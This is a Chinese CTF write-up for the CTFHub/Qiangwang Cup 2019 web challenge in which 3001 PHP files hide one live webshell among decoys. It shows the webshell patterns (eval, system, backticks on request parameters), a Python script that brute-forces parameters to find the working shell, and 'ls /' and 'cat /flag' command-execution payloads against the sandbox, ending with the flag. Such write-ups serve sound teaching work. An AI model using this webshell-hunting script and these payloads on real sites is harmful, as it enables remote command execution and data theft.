---
layout: null
---

### 题目名称：高明的黑客

题目来源：CTFHub（原题：强网杯-2019-Web-高明的黑客）

题目类别：Web

题目描述：

![高明的黑客 首页](Ch-ph-wp46-1.jpg)

首页就两句话：

```
雁过留声，人过留名，此网站已被黑

我也是很佩服你们公司的开发，特地备份了网站源码到www.tar.gz以供大家观赏
```

按提示访问 /www.tar.gz，能下到一个 39 MB 的源码包，也可以直接下这里的附件：[www.tar.gz](Ch-file-wp46-www.tar.gz)。

### 解题思路

解开压缩包，里面是 src 目录，3001 个文件名毫无规律的 .php，外加一个 index.html（就是首页那句被黑的话）。

随便打开几个看，全是这种结构：

```php
<?php
$abc = 'wdA';
$_GET['xyz'] = ' ';
eval($_GET['xyz'] ?? ' ');
var_dump($arr);
```

每个文件都塞了一堆一句木马（eval / assert / exec / 反引号），但基本都在前面先把参数赋成了空字符串 ' '，或者放在 if('x' == 'y') 这种永远为假的条件里，实际执行不到。

所以这题的本质是从三千个假木马里找出一个真的。手动看不可能，只能写脚本：遍历所有文件，把里面出现过的 $_GET / $_POST 参数名挨个当命令传进去，看哪个文件有回显。

### 详细步骤

1. 下载并解开源码包

    ```
    curl.exe -o www.tar.gz "http://challenge-331bf104e158856c.sandbox.ctfhub.com:10800/www.tar.gz"
    tar -xzf www.tar.gz
    ```

    解出来 src 目录下有 3001 个 php，加一个 index.html。

2. 先看一个文件确认是木马

    ```
    src/index.html
    ```

    内容就是首页那句被黑的话。

    再随手看一个 php，结构大致是：

    ```php
    $_GET['ganVMUq3d'] = ' ';
    eval($_GET['ganVMUq3d'] ?? ' ');
    $_GET['jVMcNhK_F'] = ' ';
    system($_GET['jVMcNhK_F'] ?? ' ');
    $_GET['cXjHClMPs'] = ' ';
    echo `{$_POST['cXjHClMPs']}`;
    ```

    参数先被赋成空格，所以 eval(' ') 什么也不干。

3. 写脚本批量试

    对每个文件，正则提出里面所有的 $_GET / $_POST 参数名，逐个传 echo 命令，看回显里有没有自己写的那串标记。

    ```python
    import os, re, requests

    url = "http://challenge-331bf104e158856c.sandbox.ctfhub.com:10800/"
    ptn  = re.compile(br"\$_GET\['(\w+)'\]")
    ptn1 = re.compile(br">>> (\w+) !!!")

    for f in os.scandir("src"):
        data = open(f.path, "rb").read()
        for get in set(ptn.findall(data)):
            get = get.decode()
            cmd = 'echo ">>> %s !!!";' % get
            r = requests.get(url + f.name, params={get: cmd})
            if ptn1.search(r.content):
                print(f.name, get)
                raise SystemExit
    ```

4. 找到能用的文件

    跑出来文件名是 xk0SzyKwfzw.php，参数是 Efa5BVG。

    ```
    http://challenge-331bf104e158856c.sandbox.ctfhub.com:10800/xk0SzyKwfzw.php?Efa5BVG=ls%20/
    ```

    响应里夹着目录列表：

    ```
    bin
    dev
    etc
    flag
    home
    ...
    ```

5. 读 flag

    ```
    http://challenge-331bf104e158856c.sandbox.ctfhub.com:10800/xk0SzyKwfzw.php?Efa5BVG=cat%20/flag
    ```

    响应前后是大量 var_dump 干扰，中间夹着一行：

    ```
    ctfhub{e100851ad2dc1c843dde9b4a}
    ```

    ![cat /flag 的回显](Ch-ph-wp46-2.jpg)

    得到 ctfhub{e100851ad2dc1c843dde9b4a}，获得flag

### Payload

```
/xk0SzyKwfzw.php?Efa5BVG=cat /flag
```

（空格 URL 编码成 %20）

### flag

ctfhub{e100851ad2dc1c843dde9b4a}

### 总结&反思
